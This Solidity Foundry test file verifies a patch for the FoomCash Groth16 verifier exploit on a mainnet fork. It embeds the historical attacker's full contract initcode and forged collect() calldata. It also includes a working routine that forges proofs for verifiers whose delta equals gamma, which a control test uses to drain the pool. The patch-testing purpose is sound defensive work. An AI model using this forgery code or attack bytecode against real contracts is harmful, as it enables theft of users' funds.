// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the FoomCash Groth16 verifier (Feb 2026).
//
// The fix (patch/fix.diff): the verifier's four `delta` constants are replaced by
// delta' = d*G2, the value one snarkjs Phase 2 contribution (`zkey contribute`) gives,
// instead of the untouched placeholder delta == gamma == G2 generator. alpha, beta,
// gamma and IC[] are unchanged (a Phase 2 contribution does not touch them).
// d = keccak256("crypto.training/FoomCash/withdraw-phase2-contribution") mod r.
//
// patch/runtime/<address>.hex is the patched source (patch/src/src/Withdraw.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Honest proofs: a Phase 2 contribution scales the proving key's delta-divided terms
// by 1/d, so a proof made with the contributed key satisfies the new check exactly when
// C' = C / d for an honest proof (A, B, C) under the old key: e(C/d, d*delta) = e(C, delta).
// The functionality tests take a real winner's collect() proof from mainnet
// (tx 0xba6bef13a05054ce0a8b29c3c0d38012a4142769cc0d39b2a4e5687e1cf6a86c, block 22845990)
// and convert it this way. That requires knowing d, which is why this patched key is a
// teaching model: a real deployment must run a ceremony whose d is destroyed.
//
// Run offline: _shared/run_poc.sh 2026-02-FoomCash_Groth16_exp --match-path test/FoomCash_Groth16_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}

interface IWithdrawVerifier {
    function verifyProof(uint256[2] calldata, uint256[2][2] calldata, uint256[2] calldata, uint256[7] calldata)
        external
        view
        returns (bool);
}

interface IFoomLottery {
    function collect(
        uint256[2] calldata _pA,
        uint256[2][2] calldata _pB,
        uint256[2] calldata _pC,
        uint256 _root,
        uint256 _nullifierHash,
        address _recipient,
        address _relayer,
        uint256 _fee,
        uint256 _refund,
        uint256 _rewardbits,
        uint256 _invest
    ) external payable;
}

contract FoomCashGroth16PatchTest is Test {
    address constant ATTACKER = 0x46c403e3DcAF219D9D4De167cCc4e0dd8E81Eb72;
    address constant ATTACK_CONTRACT = 0x256a5D6852Fa5B3C55D3b132e3669A0bdE42e22c;
    address constant MIXER = 0x239AF915abcD0a5DCB8566e863088423831951f8;
    address constant VERIFIER = 0xc043865fb4D542E2bc5ed5Ed9A2F0939965671A6;
    address constant FOOM = 0xd0D56273290D339aaF1417D9bfa1bb8cFe8A0933;
    uint256 constant FORK_BLOCK = 24_539_649;
    uint256 constant EXPECTED_PROFIT = 19_695_576_757_802_192_910_518_134_117_126;

    // The historical CREATE initcode, copied verbatim from test/FoomCash_Groth16_exp.sol
    // (the full attack tx input; constructor args = mixer, FOOM, attacker).
    bytes constant CREATE_INITCODE =
        hex"6080604052346103985760606108cb803803809161001c826103ec565b608039"
        hex"126103985761002c61044a565b61003660a0610460565b61004060c061046056"
        hex"5b906100de6100d06001600160a01b0384166100d86100c85f5160206108ab5f"
        hex"395f51905f5261007b5f51602061088b5f395f51905f52610488565b7f1f6506"
        hex"5c751b66705bf4f69395981d5cb7058be6ec368ad4ff3271d7f3548526089273"
        hex"73f55a95d6959d95b3f3f11ddd268ec502dab1ea81116103c9576100c2906104"
        hex"d5565b92610676565b9390926106df565b9390926107b1565b90610820565b60"
        hex"40949091906001600160a01b03165f5b601e81106101ef575b505084516370a0"
        hex"823160e01b81523060048201526001600160a01b039390931693929150602090"
        hex"5081602481865afa9081156101bb575f916101c0575b5080610149575b835160"
        hex"3990816108528239f35b835163a9059cbb60e01b81526001600160a01b039290"
        hex"92166004830152602482015290602090829060449082905f905af180156101bb"
        hex"5761018c575b808061013c565b6101ad9060203d6020116101b4575b6101a581"
        hex"83610417565b81019061065e565b505f610185565b503d61019b565b61064456"
        hex"5b6101e2915060203d6020116101e8575b6101da8183610417565b8101906106"
        hex"4f565b5f610135565b503d6101d0565b6101f88161052f565b63dead00008111"
        hex"61039c5761021f6102176102128361051b565b610748565b908787610820565b"
        hex"61022b8a93929361043a565b7f245229d9b076b3c0e8a4d70bde8c1cccffa08a"
        hex"9fae7557b165b3b0dbd653e2c781527f253ec85988dbb84e46e94b5efa3373b4"
        hex"7a000b4ac6c86b2d4b798d274a182302602082015261027d8b61043a565b9161"
        hex"02878c61043a565b7f07090a82e8fabbd39299be24705b92cf208ee8b3487f6f"
        hex"2b39ff27978a29a1db81527f2424bcc1f60a5472685fd50705b2809626e17012"
        hex"0acaf441e133a2bd5e61d244602082015283526102db8c61043a565b7f0ae113"
        hex"5cffdaf227c5dc266740607aa930bc3bd92ddc2b135086d9da2dfd3e2a81527f"
        hex"2b86859fd3d55c9d150fb3f0aeba798826493dd73d357ab0f9fdaced9fc81829"
        hex"602082015260208401526103328c61043a565b9485526020850152853b156103"
        hex"98576103618a5f948d519687958695631611224f60e01b875260048701610576"
        hex"565b038183875af1908161037e575b50155f036100f8576001016100ef565b80"
        hex"61038c5f61039293610417565b80610545565b5f61036e565b5f80fd5b61021f"
        hex"6102176102126103c46103b185610509565b5f5160206108ab5f395f51905f52"
        hex"900690565b610488565b6103c46103b16100c2926104b3565b634e487b7160e0"
        hex"1b5f52604160045260245ffd5b6080601f91909101601f191681019060016001"
        hex"60401b0382119082101761041257604052565b6103d8565b601f909101601f19"
        hex"168101906001600160401b0382119082101761041257604052565b9061044860"
        hex"40519283610417565b565b608051906001600160a01b03821682036103985756"
        hex"5b51906001600160a01b038216820361039857565b634e487b7160e01b5f5260"
        hex"1160045260245ffd5b5f5160206108ab5f395f51905f5203905f5160206108ab"
        hex"5f395f51905f5282116104ae57565b610474565b7373f55a95d6959d95b3f3f1"
        hex"1ddd268ec502dab1e9198101919082116104ae57565b7373f55a95d6959d95b3"
        hex"f3f11ddd268ec502dab1ea03907373f55a95d6959d95b3f3f11ddd268ec502da"
        hex"b1ea82116104ae57565b63deacffff198101919082116104ae57565b63dead00"
        hex"00039063dead000082116104ae57565b64174876c0f001908164174876c0f011"
        hex"6104ae57565b5f91031261039857565b905f905b600282106105605750505056"
        hex"5b6020806001928551815201930191019091610553565b939195949290956105"
        hex"8c8561020081019861054f565b5f604086015b6002821061060a575050506101"
        hex"e09284926105b56105e09360c05f98019061054f565b5f51602061088b5f395f"
        hex"51905f526101008501526101208401526001600160a01b031661014083015256"
        hex"5b6001600160a01b03831661016082015282610180820152826101a082015260"
        hex"076101c08201520152565b82515f90825b6002831061062e5750505060206040"
        hex"60019201930191019091610592565b6020806001928451815201920192019190"
        hex"610610565b6040513d5f823e3d90fd5b90816020910312610398575190565b90"
        hex"816020910312610398575180151581036103985790565b906040517f2da4c898"
        hex"b778a7d7917a2574dd4ecda9260b5a035bdcf2b6523e8001625fe40881526020"
        hex"8101927f0de6f01f6f29204b225260475d62a45e630e4e2e4afff05971cd3d92"
        hex"085894708452604082015260408160608160075afa156103985751915190565b"
        hex"906040517f296a1c01bc6a06c0541aaa77df5b7b7c9d5bdee121a0a317dd1252"
        hex"0b6331877a815260208101927f14692a5cc46c0377c344b44a985b5010e155f2"
        hex"f0825c50b58996cf0568e026118452604082015260408160608160075afa1561"
        hex"03985751915190565b906040517f0abaa5babcaa6c4dfbf86a30f488f24522e6"
        hex"3bfc51d4a0e29ec6b249bf12a54a815260208101927f1640c6aa1bbb1334ef00"
        hex"f500cb771db03874daf03b61bb2669a02eec9ea20e5184526040820152604081"
        hex"60608160075afa156103985751915190565b9190604051907e92679e5320da25"
        hex"5d62891f8eb8b9f5a817a79e1b3993f8535ac4897faa5e18825260208201937f"
        hex"0226c52f3e495dac9a1485619430ef48383dc7e8894a13c51a66a94a1621307f"
        hex"85526040830152606082015260408160808160065afa15610398575191519056"
        hex"5b91939290936040519283526020830194855260408301526060820152604081"
        hex"60808160065afa15610398575191519056fe5f80fdfea2646970667358221220"
        hex"92962f5078c47ed87dc3da4d23ac06ad650f6737b2a39deca7e84ab473c7ac55"
        hex"64736f6c634300081c00331133f8fc791e2940aa6097725856d044ed272b4bf8"
        hex"61c166a37260c39ae4be6e30644e72e131a029b85045b68181585d2833e84879"
        hex"b9709143e1f593f0000001000000000000000000000000239af915abcd0a5dcb"
        hex"8566e863088423831951f8000000000000000000000000d0d56273290d339aaf"
        hex"1417d9bfa1bb8cfe8a093300000000000000000000000046c403e3dcaf219d9d"
        hex"4de167ccc4e0dd8e81eb72";

    // collect() #1 of the attack tx, verbatim (the Playground replays these 30 calls):
    // forged proof A = alpha, B = beta, C = -vk_x; nullifier 0x174876c0f0; recipient = attacker.
    bytes constant COLLECT_1 = hex"1611224f"
        hex"245229d9b076b3c0e8a4d70bde8c1cccffa08a9fae7557b165b3b0dbd653e2c7"
        hex"253ec85988dbb84e46e94b5efa3373b47a000b4ac6c86b2d4b798d274a182302"
        hex"07090a82e8fabbd39299be24705b92cf208ee8b3487f6f2b39ff27978a29a1db"
        hex"2424bcc1f60a5472685fd50705b2809626e170120acaf441e133a2bd5e61d244"
        hex"0ae1135cffdaf227c5dc266740607aa930bc3bd92ddc2b135086d9da2dfd3e2a"
        hex"2b86859fd3d55c9d150fb3f0aeba798826493dd73d357ab0f9fdaced9fc81829"
        hex"07ea506ec33637c2040d4dccf1bdd8ebef239411d76ad8f3ae4e3ffd93e97ec8"
        hex"13f97adce41f596f48c4860431943ab24bd1a3ac8840931c8de24817191c695d"
        hex"1133f8fc791e2940aa6097725856d044ed272b4bf861c166a37260c39ae4be6e"
        hex"000000000000000000000000000000000000000000000000000000174876c0f0"
        hex"00000000000000000000000046c403e3dcaf219d9d4de167ccc4e0dd8e81eb72"
        hex"0000000000000000000000000000000000000000000000000000000000000000"
        hex"0000000000000000000000000000000000000000000000000000000000000000"
        hex"0000000000000000000000000000000000000000000000000000000000000000"
        hex"0000000000000000000000000000000000000000000000000000000000000007"
        hex"0000000000000000000000000000000000000000000000000000000000000000";
    uint256 constant ATTACK_ROOT = 0x1133f8fc791e2940aa6097725856d044ed272b4bf861c166a37260c39ae4be6e;

    string constant PATCHED_RUNTIME = "patch/runtime/0xc043865fb4d542e2bc5ed5ed9a2f0939965671a6.hex";

    // BN254 field sizes.
    uint256 constant R = 21888242871839275222246405745257275088548364400416034343698204186575808495617;
    uint256 constant Q = 21888242871839275222246405745257275088696311157297823662689037894645226208583;
    // The Phase 2 contribution secret d and its inverse mod r.
    uint256 constant D = 326929703189969954110900096083670504824994823320290019023001452569353643082;
    uint256 constant D_INV = 19402134881228613230123234809659806337348219189116592573149641071956862556036;

    // VK constants shared by both versions (from src/Withdraw.sol).
    uint256 constant ALPHAX = 16428432848801857252194528405604668803277877773566238944394625302971855135431;
    uint256 constant ALPHAY = 16846502678714586896801519656441059708016666274385668027902869494772365009666;
    uint256 constant BETAX1 = 3182164110458002340215786955198810119980427837186618912744689678939861918171;
    uint256 constant BETAX2 = 16348171800823588416173124589066524623406261996681292662100840445103873053252;
    uint256 constant BETAY1 = 4920802715848186258981584729175884379674325733638798907835771393452862684714;
    uint256 constant BETAY2 = 19687132236965066906216944365591810874384658708175106803089633851114028275753;

    // FoomLottery storage slots (forge inspect storage-layout of the verified source).
    uint256 constant NULLIFIER_SLOT = 11; // mapping(uint256 => uint256) nullifier
    uint256 constant ROOTS_SLOT = 12; // mapping(uint256 => uint256) roots

    // A real winner's collect() on mainnet (tx 0xba6bef13...a6c, block 22845990):
    // an honest proof made with the deployed (delta == gamma) proving key.
    uint256 constant H_ROOT = 11586707898547124455720237862100910638163724219639052238491327769642569782833;
    uint256 constant H_NULLIFIER = 14692450535472755620751917100242466934397073054662316961888969139164274481215;
    address constant H_RECIPIENT = 0x7938D7f05F9a8dcE7571E4f2FCfC3f453280A6Cd;
    address constant H_RELAYER = 0x67b184FE307c7d0dBE5310BF9A997d26F34911f2;
    uint256 constant H_FEE = 10_000_000 ether;
    uint256 constant H_REFUND = 0.001 ether;
    uint256 constant H_REWARDBITS = 1;
    // roots[H_ROOT] on mainnet at FORK_BLOCK (eth_getStorageAt); the offline state dump
    // only holds the slots the attack touched.
    uint256 constant H_ROOT_VALUE = 0x18;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(MIXER, "FoomLottery");
        vm.label(VERIFIER, "WithdrawG16Verifier");
        vm.label(FOOM, "FOOM");
    }

    function _applyPatch() internal {
        vm.etch(VERIFIER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The same attack as test/FoomCash_Groth16_exp.sol: replay the historical CREATE
    /// (the constructor loops collect() 30x with forged proofs) from the attacker EOA.
    function _attack() internal returns (address deployed, bytes memory revertData) {
        bytes memory initcode = CREATE_INITCODE;
        vm.startPrank(ATTACKER, ATTACKER);
        assembly {
            deployed := create(0, add(initcode, 0x20), mload(initcode))
        }
        vm.stopPrank();
        assembly {
            let size := returndatasize()
            revertData := mload(0x40)
            mstore(revertData, size)
            returndatacopy(add(revertData, 0x20), 0, size)
            mstore(0x40, add(add(revertData, 0x20), and(add(size, 31), not(31))))
        }
    }

    // ---- honest proof helpers -------------------------------------------------

    function _honestProof() internal pure returns (uint256[2] memory a, uint256[2][2] memory b, uint256[2] memory c) {
        a = [
            uint256(293549581328016027164066783778651107518062254025667206155173232972352912000),
            1526634381383314110862893450614027713036068345003123350295226415695776416103
        ];
        b = [
            [
                uint256(6557045884276380894465346192402879081528169019142142117608617594065474366509),
                1410682473842672008308928272233620352902836341923617999835034966928872065628
            ],
            [
                uint256(1447036897376908531619727570647658615207167257017416796260800228155610529186),
                14601052770391058602724846848113358115778796797299825770083963665465520635227
            ]
        ];
        c = [
            uint256(17009316752746917543359434394026968991535600622631823487377819401324518871068),
            1595460745169400037457713494880062791738004681271765794791141367535394237099
        ];
    }

    function _honestSignals() internal pure returns (uint256[7] memory s) {
        s = [
            H_ROOT,
            H_NULLIFIER,
            H_REWARDBITS,
            uint256(uint160(H_RECIPIENT)),
            uint256(uint160(H_RELAYER)),
            H_FEE,
            H_REFUND
        ];
    }

    function _ecMul(uint256 x, uint256 y, uint256 s) internal view returns (uint256[2] memory p) {
        (bool ok, bytes memory out) = address(7).staticcall(abi.encode(x, y, s));
        require(ok && out.length == 64, "ecMul failed");
        (p[0], p[1]) = abi.decode(out, (uint256, uint256));
    }

    function _ecAdd(uint256[2] memory p1, uint256[2] memory p2) internal view returns (uint256[2] memory p) {
        (bool ok, bytes memory out) = address(6).staticcall(abi.encode(p1[0], p1[1], p2[0], p2[1]));
        require(ok && out.length == 64, "ecAdd failed");
        (p[0], p[1]) = abi.decode(out, (uint256, uint256));
    }

    /// The proof a prover holding the Phase-2-contributed key would send: C' = C / d.
    function _contributedProof()
        internal
        view
        returns (uint256[2] memory a, uint256[2][2] memory b, uint256[2] memory c)
    {
        (a, b, c) = _honestProof();
        c = _ecMul(c[0], c[1], D_INV);
    }

    /// The attacker's witness-free proof for the given signals: A = alpha, B = beta, C = -vk_x.
    function _forgedProof(uint256[7] memory s)
        internal
        view
        returns (uint256[2] memory a, uint256[2][2] memory b, uint256[2] memory c)
    {
        uint256[2][8] memory ic = [
            [
                uint256(18034728625187359240665687008203446290525175909013610993380285560790626416205),
                4838911559208885749525813755160034705362283044332640132147474767273110276364
            ],
            [
                uint256(20645225571373678250368938393184144061643217843784195126034630470613271045128),
                6288099123069650552200194646860554847870547844848526797688131113668253881456
            ],
            [
                uint256(4852905862447562718278474935403876771227407113171832528653029050154354910538),
                10065332012865665165743435938337559973984855860539738446902174508538633784913
            ],
            [
                uint256(16534893255917854017020795101427343900183846939280659911923075937160731921404),
                19951628886467480903880394947569247180415085617787513331070867180467687700363
            ],
            [
                uint256(18732305876480415018530597970140394989870247575757726629755216678954111960954),
                9232068287814360066272749902975933578271857215778307427653520408208786597393
            ],
            [
                uint256(3472174801853114636158727296932603219359565814166029542144600155697980953310),
                16270067650415813887886157948744333258971959015203208043429755256233596173851
            ],
            [
                uint256(19605704167701392499887549367903988794115704858383813047741407366537936442336),
                9440834128322247987275843876415344980272732833183979934166072763619891867444
            ],
            [
                uint256(16744559741585895609495991030152364629966600022083245690889161622181634055968),
                17949893469576622609510516859158006408203704978285886568902149828372740483144
            ]
        ];
        uint256[2] memory vkx = ic[0];
        for (uint256 i = 0; i < 7; i++) {
            vkx = _ecAdd(vkx, _ecMul(ic[i + 1][0], ic[i + 1][1], s[i]));
        }
        a = [ALPHAX, ALPHAY];
        b = [[BETAX1, BETAX2], [BETAY1, BETAY2]];
        c = [vkx[0], (Q - vkx[1]) % Q];
    }

    // ---- control ---------------------------------------------------------------

    /// Control: on the original verifier the replayed CREATE drains the pool, and both an
    /// honest proof and a forged proof for the same signals verify.
    function test_vulnerable_forgedProofsDrainPool() public {
        uint256 mixerBefore = IERC20Like(FOOM).balanceOf(MIXER);
        (address deployed,) = _attack();
        uint256 profit = IERC20Like(FOOM).balanceOf(ATTACKER);
        emit log_named_decimal_uint("vulnerable: attacker FOOM", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool FOOM before", mixerBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool FOOM after", IERC20Like(FOOM).balanceOf(MIXER), 18);
        assertEq(deployed, ATTACK_CONTRACT, "attack contract deployed");
        assertEq(profit, EXPECTED_PROFIT, "attacker drains the pool");

        uint256[7] memory s = _honestSignals();
        (uint256[2] memory a, uint256[2][2] memory b, uint256[2] memory c) = _honestProof();
        assertTrue(IWithdrawVerifier(VERIFIER).verifyProof(a, b, c, s), "honest proof verifies");
        (a, b, c) = _forgedProof(s);
        assertTrue(IWithdrawVerifier(VERIFIER).verifyProof(a, b, c, s), "forged proof verifies (the bug)");

        // _forgedProof rebuilds exactly the attacker's collect() #1.
        uint256[7] memory sAttack = [ATTACK_ROOT, 0x174876c0f0, 7, uint256(uint160(ATTACKER)), 0, 0, 0];
        (a, b, c) = _forgedProof(sAttack);
        assertEq(
            abi.encodeCall(IFoomLottery.collect, (a, b, c, ATTACK_ROOT, 0x174876c0f0, ATTACKER, address(0), 0, 0, 7, 0)),
            COLLECT_1,
            "same forged proof as the attack tx"
        );
    }

    // ---- patched ---------------------------------------------------------------

    /// The patched verifier: the attacker's collect() #1 reverts with "Invalid withdraw
    /// proof"; the replayed CREATE still deploys (its constructor does not bubble up the
    /// failed collect() calls) but drains nothing. The pool keeps every FOOM.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 mixerBefore = IERC20Like(FOOM).balanceOf(MIXER);
        uint256 attackerBefore = IERC20Like(FOOM).balanceOf(ATTACKER);

        // The whole historical attack tx: 30 forged collect() calls in the constructor.
        (address deployed,) = _attack();
        assertEq(deployed, ATTACK_CONTRACT, "attack contract deploys");

        // The step the Playground records: collect() #1, byte for byte.
        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert("Invalid withdraw proof");
        (bool ok,) = MIXER.call(COLLECT_1);
        assertTrue(ok, "expectRevert consumed the revert");

        assertEq(IERC20Like(FOOM).balanceOf(ATTACKER), attackerBefore, "attacker gets no FOOM");
        assertEq(IERC20Like(FOOM).balanceOf(MIXER), mixerBefore, "pool keeps its FOOM");
        emit log_named_decimal_uint("patched: attacker FOOM", IERC20Like(FOOM).balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("patched: pool FOOM", IERC20Like(FOOM).balanceOf(MIXER), 18);
    }

    /// The patched verifier accepts the honest proof made with the contributed key and
    /// rejects both the forged proof and the old-key proof for the same signals.
    function test_patched_verifierAcceptsHonestProofOnly() public {
        _applyPatch();
        assertEq(mulmod(D, D_INV, R), 1, "D_INV is the inverse of D");
        uint256[7] memory s = _honestSignals();

        (uint256[2] memory a, uint256[2][2] memory b, uint256[2] memory c) = _contributedProof();
        assertTrue(IWithdrawVerifier(VERIFIER).verifyProof(a, b, c, s), "honest proof (contributed key) verifies");

        (a, b, c) = _forgedProof(s);
        assertFalse(IWithdrawVerifier(VERIFIER).verifyProof(a, b, c, s), "forged proof rejected");

        (a, b, c) = _honestProof();
        assertFalse(IWithdrawVerifier(VERIFIER).verifyProof(a, b, c, s), "old-key proof rejected");

        // Changing any public signal of the honest proof breaks it (here: the recipient).
        (a, b, c) = _contributedProof();
        s[3] = uint256(uint160(ATTACKER));
        assertFalse(IWithdrawVerifier(VERIFIER).verifyProof(a, b, c, s), "proof bound to its recipient");
    }

    /// End to end: a real winner's note, presented as unspent, still collects through the
    /// patched verifier. The note's nullifier was spent on mainnet, so the test clears it;
    /// roots[root] is set to its real mainnet value at the fork block.
    function test_patched_honestWinnerCanCollect() public {
        _applyPatch();
        vm.store(MIXER, keccak256(abi.encode(H_NULLIFIER, NULLIFIER_SLOT)), bytes32(0));
        vm.store(MIXER, keccak256(abi.encode(H_ROOT, ROOTS_SLOT)), bytes32(H_ROOT_VALUE));

        uint256 recipientBefore = IERC20Like(FOOM).balanceOf(H_RECIPIENT);
        uint256 relayerBefore = IERC20Like(FOOM).balanceOf(H_RELAYER);
        uint256 poolBefore = IERC20Like(FOOM).balanceOf(MIXER);

        (uint256[2] memory a, uint256[2][2] memory b, uint256[2] memory c) = _contributedProof();
        vm.deal(H_RELAYER, 1 ether);
        vm.prank(H_RELAYER);
        IFoomLottery(MIXER).collect{value: H_REFUND}(
            a, b, c, H_ROOT, H_NULLIFIER, H_RECIPIENT, H_RELAYER, H_FEE, H_REFUND, H_REWARDBITS, 0
        );

        uint256 recipientGot = IERC20Like(FOOM).balanceOf(H_RECIPIENT) - recipientBefore;
        uint256 relayerGot = IERC20Like(FOOM).balanceOf(H_RELAYER) - relayerBefore;
        emit log_named_decimal_uint("patched: winner received FOOM", recipientGot, 18);
        emit log_named_decimal_uint("patched: relayer fee FOOM", relayerGot, 18);
        assertGt(recipientGot, 0, "winner is paid");
        assertEq(relayerGot, H_FEE, "relayer gets its fee");
        assertEq(poolBefore - IERC20Like(FOOM).balanceOf(MIXER), recipientGot + relayerGot, "pool pays exactly that");

        // The note cannot be collected twice.
        vm.prank(H_RELAYER);
        vm.expectRevert("Incorrect nullifier");
        IFoomLottery(MIXER).collect{value: H_REFUND}(
            a, b, c, H_ROOT, H_NULLIFIER, H_RECIPIENT, H_RELAYER, H_FEE, H_REFUND, H_REWARDBITS, 0
        );
    }
}
